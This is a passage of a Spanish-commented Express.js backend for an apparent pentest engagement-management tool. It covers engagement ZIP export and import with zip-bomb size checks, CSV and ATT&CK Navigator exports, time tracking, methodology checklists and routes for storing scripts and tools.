  if (!req.file) return res.status(400).json({ error: "No se recibió ningún archivo" });
  const uid = uuidv4();
  await qRun(
    "INSERT INTO custom_phase_update_images (id,update_id,filename,original_name,file_size) VALUES (?,?,?,?,?)",
    [uid, req.params.updateId, req.file.filename, req.file.originalname, req.file.size]
  );
  res.status(201).json(await qRow("SELECT * FROM custom_phase_update_images WHERE id=?", [uid]));
});

app.delete("/api/engagements/:id/custom-phases/:phaseId/updates/:updateId/images/:imageId",
  auth(["admin","auditor","pentester"]), async (req, res) => {
  const img = await qRow(
    "SELECT filename FROM custom_phase_update_images WHERE id=? AND update_id=?",
    [req.params.imageId, req.params.updateId]
  );
  if (img) {
    const fp = path.join(UPLOADS_DIR, img.filename);
    if (fs.existsSync(fp)) fs.unlinkSync(fp);
    await qRun("DELETE FROM custom_phase_update_images WHERE id=?", [req.params.imageId]);
  }
  res.json({ ok: true });
});

// ── FASES - notas y comandos ──────────────────────────────────────────────────
const VALID_PHASES = ["recon","scanning","exploitation","post_exploitation"];

app.get("/api/engagements/:id/phases", auth(), async (req, res) => {
  const rows = await qRows(
    "SELECT phase, notes, commands FROM engagement_phases WHERE engagement_id=?",
    [req.params.id]
  );
  const result = {};
  VALID_PHASES.forEach(p => { result[p] = { notes: "", commands: "" }; });
  rows.forEach(r => { if (result[r.phase]) result[r.phase] = { notes: r.notes||"", commands: r.commands||"" }; });
  res.json(result);
});

app.put("/api/engagements/:id/phases", auth(ESCRIBEN), async (req, res) => {
  const phases = req.body;
  for (const phase of VALID_PHASES) {
    const pd = phases[phase];
    if (!pd) continue;
    await qRun(
      `INSERT INTO engagement_phases (engagement_id, phase, notes, commands)
       VALUES (?,?,?,?)
       ON DUPLICATE KEY UPDATE notes=VALUES(notes), commands=VALUES(commands)`,
      [req.params.id, phase, pd.notes||null, pd.commands||null]
    );
  }
  res.json({ ok: true });
});

// ── Export / Import de engagements ───────────────────────────────────────────

app.get("/api/engagements/:id/export", auth(), async (req, res) => {
  try {
    const eng = await qRow(
      "SELECT e.*, c.name AS client_name FROM engagements e JOIN clients c ON c.id=e.client_id WHERE e.id=?",
      [req.params.id]
    );
    if (!eng) return res.status(404).json({ error: "Engagement no encontrado" });
    const eid = eng.id;
    const [scope, findings, logs, evidences, customPhases, phases, engPhases, techniques, targets] = await Promise.all([
      qRows("SELECT * FROM scope_items WHERE engagement_id=?", [eid]),
      qRows("SELECT * FROM findings WHERE engagement_id=? ORDER BY created_at", [eid]),
      qRows("SELECT * FROM operation_logs WHERE engagement_id=? ORDER BY logged_at", [eid]),
      qRows("SELECT * FROM evidences WHERE engagement_id=? ORDER BY uploaded_at", [eid]),
      qRows("SELECT * FROM custom_phases WHERE engagement_id=? ORDER BY order_index", [eid]),
      qRows("SELECT * FROM phases WHERE engagement_id=?", [eid]),
      qRows("SELECT * FROM engagement_phases WHERE engagement_id=?", [eid]),
      qRows("SELECT * FROM engagement_techniques WHERE engagement_id=? ORDER BY added_at", [eid]),
      qRows("SELECT * FROM engagement_targets WHERE engagement_id=? ORDER BY created_at", [eid]),
    ]);
    // Puertos de cada target del Attack Map
    const allTargetPorts = [];
    for (const tgt of targets) {
      const ports = await qRows("SELECT * FROM target_ports WHERE target_id=?", [tgt.id]);
      allTargetPorts.push(...ports);
    }
    const phaseDocs = [], updates = [], updateImgs = [];
    for (const ph of customPhases) {
      const docs = await qRows("SELECT * FROM custom_phase_docs WHERE phase_id=?", [ph.id]);
      phaseDocs.push(...docs);
      const upds = await qRows("SELECT * FROM custom_phase_updates WHERE phase_id=? ORDER BY created_at", [ph.id]);
      for (const u of upds) {
        const imgs = await qRows("SELECT * FROM custom_phase_update_images WHERE update_id=?", [u.id]);
        updateImgs.push(...imgs);
      }
      updates.push(...upds);
    }
    const manifest = {
      version: "2.0", exported_at: new Date().toISOString(), exported_by: req.user.username,
      engagement: eng, scope, findings,
      operation_logs: logs,
      evidences: evidences.map(e => ({ ...e, zip_path: `files/${e.filename}` })),
      custom_phases: customPhases,
      phase_docs: phaseDocs.map(d => ({ ...d, zip_path: `files/${d.filename}` })),
      phase_updates: updates,
      phase_update_images: updateImgs.map(i => ({ ...i, zip_path: `files/${i.filename}` })),
      phases,
      engagement_phases: engPhases,
      techniques,
      targets,
      target_ports: allTargetPorts,
    };
    const zip = new AdmZip();
    zip.addFile("engagement.json", Buffer.from(JSON.stringify(manifest, null, 2), "utf8"));
    for (const f of [
      ...evidences.map(e => ({ filename: e.filename })),
      ...phaseDocs.map(d => ({ filename: d.filename })),
      ...updateImgs.map(i => ({ filename: i.filename })),
    ]) {
      const fp = path.join(UPLOADS_DIR, f.filename);
      if (fs.existsSync(fp)) zip.addLocalFile(fp, "files", f.filename);
    }
    const zipBuffer = zip.toBuffer();
    const safeName = eng.title.replace(/[^a-zA-Z0-9_\- ]/g, "").trim().replace(/\s+/g, "_").slice(0, 80) || "engagement";
    const dateStr  = new Date().toISOString().slice(0, 10);
    const zipName  = `${safeName}_${dateStr}.zip`;
    res.set({ "Content-Type": "application/zip", "Content-Disposition": `attachment; filename="${zipName}"`, "Content-Length": zipBuffer.length });
    res.send(zipBuffer);
  } catch (e) { console.error("Export error:", e); res.status(500).json({ error: "Error al generar el export" }); }
});

// EXPORT CSV - los hallazgos del engagement en una planilla.
function csvEscape(v) {
  if (v === null || v === undefined) return "";
  const s = String(v);
  return /[",\n\r]/.test(s) ? '"' + s.replace(/"/g, '""') + '"' : s;
}

app.get("/api/engagements/:id/findings.csv", auth(), async (req, res) => {
  try {
    const eng = await qRow("SELECT title FROM engagements WHERE id=?", [req.params.id]);
    if (!eng) return res.status(404).json({ error: "Engagement no encontrado" });
    const rows = await qRows(
      `SELECT title, severity, cvss_score_31, cvss_vector_31, affected_asset, status,
              cwe_id, cwe_name, owasp_category, mitre_technique_id, mitre_technique_name,
              business_risk, exploitability, description, recommendation, created_at
       FROM findings WHERE engagement_id=?
       ORDER BY FIELD(severity,'critical','high','medium','low','info'), cvss_score_31 DESC`,
      [req.params.id]
    );
    const cols = [
      ["title","Título"],["severity","Severidad"],["cvss_score_31","CVSS 3.1"],["cvss_vector_31","Vector CVSS"],
      ["affected_asset","Activo afectado"],["status","Estado"],["cwe_id","CWE"],["cwe_name","CWE nombre"],
      ["owasp_category","OWASP"],["mitre_technique_id","MITRE ID"],["mitre_technique_name","MITRE técnica"],
      ["business_risk","Riesgo de negocio"],["exploitability","Explotabilidad"],
      ["description","Descripción"],["recommendation","Recomendación"],["created_at","Creado"],
    ];
    const header = cols.map(c => csvEscape(c[1])).join(",");
    const lineas = rows.map(r => cols.map(c => csvEscape(r[c[0]])).join(","));
    const csv = "\uFEFF" + [header, ...lineas].join("\r\n") + "\r\n";
    const safe = String(eng.title || "engagement").replace(/[^\w.-]/g, "_").slice(0, 60);
    res.setHeader("Content-Type", "text/csv; charset=utf-8");
    res.setHeader("Content-Disposition", `attachment; filename="${safe}_hallazgos.csv"`);
    auditLog(req.user.id, req.user.username, "export_csv", "engagements", req.params.id, `Export CSV de hallazgos (${rows.length})`, req.ip);
    res.send(csv);
  } catch (e) {
    console.error("[CSV]", e.message);
    res.status(500).json({ error: "Error al generar el CSV" });
  }
});

// Helper: convierte cualquier valor de fecha a formato MySQL DATETIME (YYYY-MM-DD HH:MM:SS)
function toMysqlDatetime(val) {
  if (!val) return null;
  if (typeof val === 'string' && /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}$/.test(val)) return val;
  const d = new Date(val);
  if (isNaN(d.getTime())) return null;
  return d.toISOString().slice(0, 19).replace('T', ' ');
}
function toMysqlDate(val) {
  if (!val) return null;
  if (typeof val === 'string' && /^\d{4}-\d{2}-\d{2}$/.test(val)) return val;
  const d = new Date(val);
  if (isNaN(d.getTime())) return null;
  return d.toISOString().slice(0, 10);
}

const importUpload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 500 * 1024 * 1024 } });
// 🔴 U-08: el ZIP se descomprimía sin tope: un archivo chico que declara gigas llenaba la memoria
// y el disco. adm-zip corta cada entrada en su tamaño declarado, así que alcanza con revisar lo
// declarado ANTES de descomprimir nada. Los topes siguen los de las subidas (100 MB por archivo).
const ZIP_MAX_ENTRADAS = 10000;
const ZIP_MAX_ARCHIVO  = 100 * 1024 * 1024;
const ZIP_MAX_MANIFEST = 50 * 1024 * 1024;
const ZIP_MAX_TOTAL    = 2 * 1024 * 1024 * 1024;
function problemaDeZip(zip) {
  const entradas = zip.getEntries();
  if (entradas.length > ZIP_MAX_ENTRADAS) return `ZIP con demasiadas entradas (máximo ${ZIP_MAX_ENTRADAS})`;
  let total = 0;
  for (const e of entradas) {
    if (e.isDirectory) continue;
    const tam = Number(e.header.size) || 0;
    const tope = e.entryName === "engagement.json" ? ZIP_MAX_MANIFEST : ZIP_MAX_ARCHIVO;
    if (tam > tope) return `ZIP inválido: ${e.entryName.slice(0, 100)} supera el tamaño permitido`;
    total += tam;
  }
  if (total > ZIP_MAX_TOTAL) return "ZIP inválido: el contenido descomprimido supera el máximo permitido";
  return null;
}

app.post("/api/engagements/import", auth(["admin","auditor"]), importUpload.single("file"), async (req, res) => {
  if (!req.file) return res.status(400).json({ error: "No se recibió ningún archivo" });
  if (!req.file.originalname.endsWith(".zip")) return res.status(400).json({ error: "El archivo debe ser un .zip" });
  try {
    const zip = new AdmZip(req.file.buffer);
    const problema = problemaDeZip(zip);
    if (problema) return res.status(400).json({ error: problema });
    const manifestEntry = zip.getEntry("engagement.json");
    if (!manifestEntry) return res.status(400).json({ error: "ZIP inválido: falta engagement.json" });
    const manifest = JSON.parse(manifestEntry.getData().toString("utf8"));
    if (!manifest.version || !manifest.engagement) return res.status(400).json({ error: "engagement.json inválido" });
    const src = manifest.engagement;
    const newEngId = uuidv4();
    let clientId = null;
    if (src.client_id) {
      const existing = await qRow("SELECT id FROM clients WHERE id=?", [src.client_id]);
      if (existing) { clientId = src.client_id; }
      else if (src.client_name) {
        const byName = await qRow("SELECT id FROM clients WHERE name=?", [src.client_name]);
        if (byName) { clientId = byName.id; }
        else { clientId = uuidv4(); await qRun("INSERT INTO clients (id, name, created_by) VALUES (?,?,?)", [clientId, src.client_name, req.user.id]); }
      }
    }
    if (!clientId) return res.status(400).json({ error: "No se pudo resolver el cliente" });
    await qRun(
      `INSERT INTO engagements (id,client_id,title,codename,type,methodology,mode,status,current_phase,start_date,end_date,rules_of_engagement,notes,created_by) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)`,
      [newEngId, clientId, src.title, src.codename||null, src.type||"web_app", src.methodology||"ptes", src.mode||"pentesting", "planned", src.current_phase||"planning", toMysqlDate(src.start_date), toMysqlDate(src.end_date), src.rules_of_engagement||null, src.notes||null, req.user.id]
    );
    const fileMap = {};
    for (const entry of zip.getEntries().filter(e => e.entryName.startsWith("files/") && !e.isDirectory)) {
      const oldFn = entry.entryName.replace("files/", "");
      const newFn = uuidv4();
      fs.writeFileSync(path.join(UPLOADS_DIR, newFn), entry.getData());
      fileMap[oldFn] = newFn;
    }
    for (const s of (manifest.scope || [])) {
      await qRun(
        "INSERT INTO scope_items (id,engagement_id,type,value,in_scope,notes,os_type,ports,pwned) VALUES (?,?,?,?,?,?,?,?,?)",
        [uuidv4(), newEngId, s.type||'domain', s.value, s.in_scope??1, s.notes||null,
         s.os_type||null, s.ports ? JSON.stringify(s.ports) : null, s.pwned ? 1 : 0]
      );
    }
    const findingIdMap = {};
    for (const f of (manifest.findings || [])) {
      const newFid = uuidv4(); findingIdMap[f.id] = newFid;
      await qRun(
        `INSERT INTO findings
         (id,engagement_id,phase_type,title,severity,business_risk,exploitability,status,
          owasp_category,owasp_year,description,steps_to_reproduce,affected_asset,
          recommendation,executive_summary,cvss_score_31,cvss_vector_31,
          cwe_id,cwe_name,mitre_tactic,mitre_technique_id,mitre_technique_name,created_by)
         VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)`,
        [newFid, newEngId, f.phase_type||null, f.title, f.severity||"medium", f.business_risk||null,
         f.exploitability||null, f.status||"open", f.owasp_category||null, f.owasp_year||null,
         f.description||null, f.steps_to_reproduce||null, f.affected_asset||null,
         f.recommendation||null, f.executive_summary||null, f.cvss_score_31||null,
         f.cvss_vector_31||null, f.cwe_id||null, f.cwe_name||null,
         f.mitre_tactic||null, f.mitre_technique_id||null, f.mitre_technique_name||null,
         req.user.id]
      );
    }
    for (const l of (manifest.operation_logs || [])) {
      await qRun(
        "INSERT INTO operation_logs (id,engagement_id,phase_type,logged_at,tool,command,target,notes,outcome,created_by) VALUES (?,?,?,?,?,?,?,?,?,?)",
        [uuidv4(), newEngId, l.phase_type||null, toMysqlDatetime(l.logged_at)||toMysqlDatetime(new Date()),
         l.tool||null, l.command||null, l.target||null, l.notes||null, l.outcome||null, req.user.id]
      );
    }
    const evidenceImportStats = { total: (manifest.evidences || []).length, imported: 0, skipped: [] };
    for (const ev of (manifest.evidences || [])) {
      const newFn = fileMap[ev.filename];
      if (!newFn) {
        evidenceImportStats.skipped.push({ filename: ev.filename, reason: 'no_file_in_zip' });
        console.warn(`[import] evidence skipped - filename "${ev.filename}" not found in fileMap. fileMap keys: ${Object.keys(fileMap).join(', ')}`);
        continue;
      }
      await qRun("INSERT INTO evidences (id,engagement_id,finding_id,phase_type,filename,original_name,file_type,file_size,caption,uploaded_by) VALUES (?,?,?,?,?,?,?,?,?,?)", [uuidv4(), newEngId, findingIdMap[ev.finding_id]||null, ev.phase_type||null, newFn, ev.original_name, ev.file_type, ev.file_size, ev.caption||null, req.user.id]);
      evidenceImportStats.imported++;
    }
    const phaseIdMap = {};
    for (const ph of (manifest.custom_phases || [])) {
      const newPhId = uuidv4(); phaseIdMap[ph.id] = newPhId;
      await qRun("INSERT INTO custom_phases (id,engagement_id,name,description,work_plan,status,order_index,created_by) VALUES (?,?,?,?,?,?,?,?)", [newPhId, newEngId, ph.name, ph.description||null, ph.work_plan||null, ph.status||"not_started", ph.order_index||0, req.user.id]);
    }
    for (const d of (manifest.phase_docs || [])) {
      const newFn = fileMap[d.filename]; if (!newFn || !phaseIdMap[d.phase_id]) continue;
      await qRun("INSERT INTO custom_phase_docs (id,phase_id,engagement_id,filename,original_name,file_type,file_size,caption,uploaded_by) VALUES (?,?,?,?,?,?,?,?,?)", [uuidv4(), phaseIdMap[d.phase_id], newEngId, newFn, d.original_name, d.file_type, d.file_size, d.caption||null, req.user.id]);
    }
    const updateIdMap = {};
    for (const u of (manifest.phase_updates || [])) {
      if (!phaseIdMap[u.phase_id]) continue;
      const newUid = uuidv4(); updateIdMap[u.id] = newUid;
      await qRun("INSERT INTO custom_phase_updates (id,phase_id,content,author_name,created_by) VALUES (?,?,?,?,?)", [newUid, phaseIdMap[u.phase_id], u.content, u.author_name||req.user.username, req.user.id]);
    }
    for (const i of (manifest.phase_update_images || [])) {
      const newFn = fileMap[i.filename]; if (!newFn || !updateIdMap[i.update_id]) continue;
      await qRun("INSERT INTO custom_phase_update_images (id,update_id,filename,original_name,file_size) VALUES (?,?,?,?,?)", [uuidv4(), updateIdMap[i.update_id], newFn, i.original_name, i.file_size]);
    }
    // Restore phases status metadata
    await ensurePhases(newEngId); // crea las 6 filas con status not_started si no existen
    for (const ph of (manifest.phases || [])) {
      await qRun(
        "UPDATE phases SET status=?, started_at=?, completed_at=?, metadata=? WHERE engagement_id=? AND phase_type=?",
        [ph.status||'not_started', toMysqlDatetime(ph.started_at), toMysqlDatetime(ph.completed_at), ph.metadata||null, newEngId, ph.phase_type]
      );
    }
    // Restore engagement_phases (notes/commands per phase)
    for (const ep of (manifest.engagement_phases || [])) {
      await qRun(
        `INSERT INTO engagement_phases (engagement_id, phase, notes, commands)
         VALUES (?,?,?,?)
         ON DUPLICATE KEY UPDATE notes=VALUES(notes), commands=VALUES(commands)`,
        [newEngId, ep.phase, ep.notes||null, ep.commands||null]
      );
    }
    // Restore techniques
    for (const tech of (manifest.techniques || [])) {
      await qRun(
        "INSERT INTO engagement_techniques (id,engagement_id,phase_type,mitre_id,name,tactic,tool,notes,added_by) VALUES (?,?,?,?,?,?,?,?,?)",
        [uuidv4(), newEngId, tech.phase_type||null, tech.mitre_id||null, tech.name||'',
         tech.tactic||null, tech.tool||null, tech.notes||null, req.user.id]
      );
    }
    // ── Attack Map - targets ─────────────────────────────────────────────────
    const targetIdMap = {};
    for (const tgt of (manifest.targets || [])) {
      const newTid = uuidv4();
      targetIdMap[tgt.id] = newTid;
      await qRun(
        `INSERT INTO engagement_targets
         (id,engagement_id,ip_address,fqdn,url_address,os_type,owned,notes,x_position,y_position)
         VALUES (?,?,?,?,?,?,?,?,?,?)`,
        [newTid, newEngId, tgt.ip_address || null, tgt.fqdn || null, tgt.url_address || null,
         tgt.os_type || 'other', tgt.owned || 0, tgt.notes || null,
         tgt.x_position || null, tgt.y_position || null]
      );
    }
    for (const tgt of (manifest.targets || [])) {
      if (tgt.jumped_from_id && targetIdMap[tgt.jumped_from_id] && targetIdMap[tgt.id]) {
        await qRun(
          "UPDATE engagement_targets SET jumped_from_id=? WHERE id=?",
          [targetIdMap[tgt.jumped_from_id], targetIdMap[tgt.id]]
        );
      }
    }
    for (const p of (manifest.target_ports || [])) {
      const newTid = targetIdMap[p.target_id];
      if (!newTid) continue;
      await qRun(
        `INSERT IGNORE INTO target_ports
         (id,target_id,engagement_id,port_number,protocol,state,service_name,product,version,extra_info)
         VALUES (?,?,?,?,?,?,?,?,?,?)`,
        [uuidv4(), newTid, newEngId, p.port_number, p.protocol || 'tcp', p.state || 'open',
         p.service_name || null, p.product || null, p.version || null, p.extra_info || null]
      );
    }
    const imported = await qRow("SELECT e.*, c.name AS client_name FROM engagements e JOIN clients c ON c.id=e.client_id WHERE e.id=?", [newEngId]);
    console.log(`[import] OK - eng ${newEngId} | fileMap keys: ${Object.keys(fileMap).length} | evidences: ${evidenceImportStats.imported}/${evidenceImportStats.total}`);
    if (evidenceImportStats.skipped.length) console.warn('[import] evidences skipped:', JSON.stringify(evidenceImportStats.skipped));
    res.status(201).json({ ok: true, engagement: imported, _import_stats: { evidences: evidenceImportStats, files_in_zip: Object.keys(fileMap).length } });
  } catch (e) { console.error("Import error:", e); res.status(500).json({ error: `Error al importar: ${e.message}` }); }
});

// ── Técnicas del engagement ───────────────────────────────────────────────────
app.get("/api/engagements/:id/techniques", auth(), async (req, res) => {
  const rows = await qRows(
    "SELECT et.*, usr.full_name AS added_by_name FROM engagement_techniques et LEFT JOIN users usr ON usr.id=et.added_by WHERE et.engagement_id=? ORDER BY et.added_at DESC",
    [req.params.id]
  );
  res.json(rows);
});

app.post("/api/engagements/:id/techniques", auth(["admin","auditor","pentester"]), async (req, res) => {
  const { mitre_id, name, tactic, tool, notes, custom_phase_id, phase_type } = req.body;
  if (!name?.trim()) return res.status(400).json({ error: "El nombre es requerido" });
  const uid = uuidv4();
  await qRun(
    "INSERT INTO engagement_techniques (id,engagement_id,custom_phase_id,phase_type,mitre_id,name,tactic,tool,notes,added_by) VALUES (?,?,?,?,?,?,?,?,?,?)",
    [uid, req.params.id, custom_phase_id||null, phase_type||null, mitre_id||null, name.trim(), tactic||null, tool||null, notes||null, req.user.id]
  );
  res.status(201).json(await qRow("SELECT * FROM engagement_techniques WHERE id=?", [uid]));
});

app.delete("/api/engagements/:id/techniques/:techId", auth(["admin","auditor","pentester"]), async (req, res) => {
  await qRun("DELETE FROM engagement_techniques WHERE id=? AND engagement_id=?", [req.params.techId, req.params.id]);
  res.json({ ok: true });
});

// ── Export de técnicas como capa ATT&CK Navigator (interoperable con Gjallarhorn) ──
const _COLOR_FASE = {
  planning: "#8b5cf6", recon: "#3b82f6", scanning: "#06b6d4",
  exploitation: "#e8192c", post_exploitation: "#f97316", reporting: "#22c55e",
};
app.get("/api/engagements/:id/attack-navigator.json", auth(), async (req, res) => {
  const eng = await qRow("SELECT name FROM engagements WHERE id=?", [req.params.id]);
  if (!eng) return res.status(404).json({ error: "Engagement no encontrado" });
  const tecs = await qRows(
    "SELECT mitre_id, name, tactic, phase_type, notes FROM engagement_techniques WHERE engagement_id=? AND mitre_id IS NOT NULL AND mitre_id<>''",
    [req.params.id]
  );
  const vistas = new Map();
  for (const t of tecs) { const k = String(t.mitre_id).toUpperCase().trim(); if (!vistas.has(k)) vistas.set(k, t); }
  const techniques = [...vistas.entries()].map(([id, t]) => ({
    techniqueID: id,
    color: _COLOR_FASE[t.phase_type] || "#e8192c",
    comment: [t.name, t.tactic, t.notes].filter(Boolean).join(" - ").slice(0, 500),
    enabled: true,
  }));
  const layer = {
    name: `Gungnir - ${eng.name}`.slice(0, 120),
    versions: { attack: "14", navigator: "4.9", layer: "4.5" },
    domain: "enterprise-attack",
    description: `Técnicas ATT&CK ejercidas en el engagement (Gungnir)`,
    techniques,
    gradient: { colors: ["#ffffff", "#e8192c"], minValue: 0, maxValue: 100 },
    legendItems: [], showTacticRowBackground: false, hideDisabled: false,
  };
  res.setHeader("Content-Type", "application/json; charset=utf-8");
  res.setHeader("Content-Disposition", `attachment; filename="attack-navigator-${req.params.id}.json"`);
  res.send(JSON.stringify(layer, null, 2));
});

// ── Registro de tiempo por fase y operador ────────────────────────────────────
app.get("/api/engagements/:id/time", auth(), async (req, res) => {
  const rows = await qRows(
    `SELECT te.*, COALESCE(u.full_name, u.username) AS user_name, cp.name AS custom_phase_name
       FROM time_entries te
       LEFT JOIN users u ON u.id = te.user_id
       LEFT JOIN custom_phases cp ON cp.id = te.custom_phase_id
      WHERE te.engagement_id = ?
      ORDER BY te.worked_on DESC, te.created_at DESC`,
    [req.params.id]
  );
  const resumen = { total_minutes: 0, por_fase: {}, por_operador: {} };
  for (const r of rows) {
    resumen.total_minutes += r.minutes || 0;
    const fase = r.custom_phase_name || r.phase_type || "sin_fase";
    resumen.por_fase[fase] = (resumen.por_fase[fase] || 0) + (r.minutes || 0);
    const quien = r.user_name || "-";
    resumen.por_operador[quien] = (resumen.por_operador[quien] || 0) + (r.minutes || 0);
  }
  res.json({ entries: rows, resumen });
});

app.post("/api/engagements/:id/time", auth(ESCRIBEN), async (req, res) => {
  const b = req.body || {};
  let minutes = Number.isFinite(+b.minutes) ? Math.round(+b.minutes) : null;
  if (minutes == null && Number.isFinite(+b.hours)) minutes = Math.round(+b.hours * 60);
  if (!minutes || minutes <= 0) return res.status(400).json({ error: "Cargá los minutos u horas trabajadas" });
  if (minutes > 24 * 60) return res.status(400).json({ error: "Una entrada no puede superar las 24 horas" });
  const id = uuidv4();
  await qRun(
    `INSERT INTO time_entries (id, engagement_id, phase_type, custom_phase_id, user_id, minutes, note, worked_on)
     VALUES (?,?,?,?,?,?,?,?)`,
    [id, req.params.id, b.phase_type || null, b.custom_phase_id || null, req.user.id, minutes,
     (b.note || "").toString().slice(0, 500) || null,
     b.worked_on ? String(b.worked_on).slice(0, 10) : new Date(Date.now() - 3 * 3600 * 1000).toISOString().slice(0, 10)]
  );
  res.status(201).json(await qRow("SELECT * FROM time_entries WHERE id=?", [id]));
});

app.delete("/api/engagements/:id/time/:entryId", auth(ESCRIBEN), async (req, res) => {
  const e = await qRow("SELECT user_id FROM time_entries WHERE id=? AND engagement_id=?", [req.params.entryId, req.params.id]);
  if (!e) return res.status(404).json({ error: "No encontrado" });
  if (!["admin", "auditor"].includes(req.user.role) && e.user_id !== req.user.id)
    return res.status(403).json({ error: "Sólo podés borrar tus propias entradas" });
  await qRun("DELETE FROM time_entries WHERE id=? AND engagement_id=?", [req.params.entryId, req.params.id]);
  res.json({ ok: true });
});

// ── Cobertura de metodología (checklist WSTG / PTES) ──────────────────────────
const _MET_ESTADOS = ["pending", "tested", "not_applicable"];
app.get("/api/engagements/:id/methodology", auth(), async (req, res) => {
  const framework = String(req.query.framework || "owasp_wstg");
  const catalogo = METODOLOGIAS[framework];
  if (!catalogo) return res.status(400).json({ error: "Framework no soportado" });
  const guardados = await qRows(
    "SELECT item_key, status, note FROM methodology_checks WHERE engagement_id=? AND framework=?",
    [req.params.id, framework]
  );
  const porClave = new Map(guardados.map((g) => [g.item_key, g]));
  const items = catalogo.map((it) => {
    const g = porClave.get(it.key);
    return { ...it, status: g?.status || "pending", note: g?.note || "" };
  });
  const resumen = { total: items.length, tested: 0, not_applicable: 0, pending: 0 };
  for (const it of items) resumen[it.status] = (resumen[it.status] || 0) + 1;
  const aplicables = resumen.total - resumen.not_applicable;
  resumen.coverage_pct = aplicables > 0 ? Math.round((resumen.tested / aplicables) * 100) : 0;
  res.json({ framework, items, resumen });
});

app.put("/api/engagements/:id/methodology/:itemKey", auth(ESCRIBEN), async (req, res) => {
  const framework = String((req.body && req.body.framework) || "owasp_wstg");
  const catalogo = METODOLOGIAS[framework];
  if (!catalogo) return res.status(400).json({ error: "Framework no soportado" });
  if (!catalogo.some((it) => it.key === req.params.itemKey))
    return res.status(400).json({ error: "El ítem no pertenece al framework" });
  const status = _MET_ESTADOS.includes(req.body?.status) ? req.body.status : "pending";
  const note = (req.body?.note || "").toString().slice(0, 1000) || null;
  await qRun(
    `INSERT INTO methodology_checks (id, engagement_id, framework, item_key, status, note, updated_by)
     VALUES (UUID(),?,?,?,?,?,?)
     ON DUPLICATE KEY UPDATE status=VALUES(status), note=VALUES(note), updated_by=VALUES(updated_by)`,
    [req.params.id, framework, req.params.itemKey, status, note, req.user.id]
  );
  res.json({ ok: true, item_key: req.params.itemKey, status, note });
});

// ── STATIC (producción) ───────────────────────────────────────────────────────
// Docker: dist copiado a ./public. Dev/install.sh: ../frontend/dist
const DIST = fs.existsSync(path.join(__dirname, "public"))
  ? path.join(__dirname, "public")
  : path.join(__dirname, "..", "frontend", "dist");
// ── Scripts custom ───────────────────────────────────────────────────────────
// mysql2 ya entrega parseadas las columnas JSON: JSON.parse sobre un array fallaba.
// 🔴 U-06: el arsenal y los overrides de comandos y scripts seguían con JSON.parse directo (con
// un comando propio cargado, GET /api/arsenal/commands daba 500); ahora pasan todos por acá.
const jsonOLista = v => (!v ? [] : typeof v === "string" ? JSON.parse(v) : v);
const parseScriptRow = r => ({
  ...r,
  mitre_ids:     jsonOLista(r.mitre_ids),
  related_tools: jsonOLista(r.related_tools),
  tags:          jsonOLista(r.tags),
});

app.get("/api/scripts", auth(), async (req, res) => {
  const rows = await qRows("SELECT s.*, u.full_name AS author_name FROM scripts s LEFT JOIN users u ON u.id=s.created_by ORDER BY s.category, s.name");
  res.json(rows.map(parseScriptRow));
});

app.post("/api/scripts", auth(["admin"]), async (req, res) => {
  const { name, description, category, platform, language, content, mitre_ids, related_tools, tags, notes, severity, script_type } = req.body;
  if (!name?.trim() || !content?.trim()) return res.status(400).json({ error: "name y content son requeridos" });
  const id = uuidv4();
  await qRun(
    "INSERT INTO scripts (id,name,description,category,platform,language,content,mitre_ids,related_tools,tags,notes,severity,script_type,created_by) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
    [id, name.trim(), description?.trim()||null, category?.trim()||'General',
     platform||'linux', language||'bash', content.trim(),
     JSON.stringify(mitre_ids||[]), JSON.stringify(related_tools||[]), JSON.stringify(tags||[]),
     notes?.trim()||null, severity||'info', script_type||'detection', req.user.id]
  );
  await auditLog(req.user.id, req.user.username, 'create', 'script', id, `Script: ${name}`, req.ip);
  const row = await qRow("SELECT s.*, u.full_name AS author_name FROM scripts s LEFT JOIN users u ON u.id=s.created_by WHERE s.id=?", [id]);
  res.status(201).json(parseScriptRow(row));
});

app.put("/api/scripts/:id", auth(["admin"]), async (req, res) => {
  const s = await qRow("SELECT * FROM scripts WHERE id=?", [req.params.id]);
  if (!s) return res.status(404).json({ error: "No encontrado" });
  const { name, description, category, platform, language, content, mitre_ids, related_tools, tags, notes, severity, script_type } = req.body;
  await qRun(
    "UPDATE scripts SET name=?,description=?,category=?,platform=?,language=?,content=?,mitre_ids=?,related_tools=?,tags=?,notes=?,severity=?,script_type=? WHERE id=?",
    [name?.trim()||s.name, description?.trim()||null, category?.trim()||s.category,
     platform||s.platform, language||s.language, content?.trim()||s.content,
     JSON.stringify(mitre_ids||[]), JSON.stringify(related_tools||[]), JSON.stringify(tags||[]),
     notes?.trim()||null, severity||s.severity, script_type||s.script_type, req.params.id]
  );
  const updated = await qRow("SELECT s.*, u.full_name AS author_name FROM scripts s LEFT JOIN users u ON u.id=s.created_by WHERE s.id=?", [req.params.id]);
  res.json(parseScriptRow(updated));
});

app.delete("/api/scripts/:id", auth(["admin"]), async (req, res) => {
  const s = await qRow("SELECT * FROM scripts WHERE id=?", [req.params.id]);
  if (!s) return res.status(404).json({ error: "No encontrado" });
  await qRun("DELETE FROM scripts WHERE id=?", [req.params.id]);
  await auditLog(req.user.id, req.user.username, 'delete', 'script', req.params.id, `Script: ${s.name}`, req.ip);
  res.json({ ok: true });
});

// ── Arsenal custom ────────────────────────────────────────────────────────────
app.get("/api/arsenal/tools", auth(), async (req, res) => {
  const tools = await qRows("SELECT * FROM arsenal_tools ORDER BY arsenal_cat, label");
  res.json(tools);
});

app.post("/api/arsenal/tools", auth(["admin"]), async (req, res) => {
  const { key_name, label, description, arsenal_cat, kali } = req.body;
  if (!key_name?.trim() || !label?.trim()) return res.status(400).json({ error: "key_name y label son requeridos" });
  // check unique key
  const existing = await qRow("SELECT id FROM arsenal_tools WHERE key_name=?", [key_name.trim()]);
  if (existing) return res.status(409).json({ error: "Ya existe una herramienta con ese key" });
  const id = uuidv4();
  await qRun(
    "INSERT INTO arsenal_tools (id,key_name,label,description,arsenal_cat,kali,created_by) VALUES (?,?,?,?,?,?,?)",
    [id, key_name.trim(), label.trim(), description?.trim()||null, arsenal_cat||'util', kali||'no', req.user.id]
  );
  await auditLog(req.user.id, req.user.username, 'create', 'arsenal_tool', id, `Herramienta: ${label}`, req.ip);
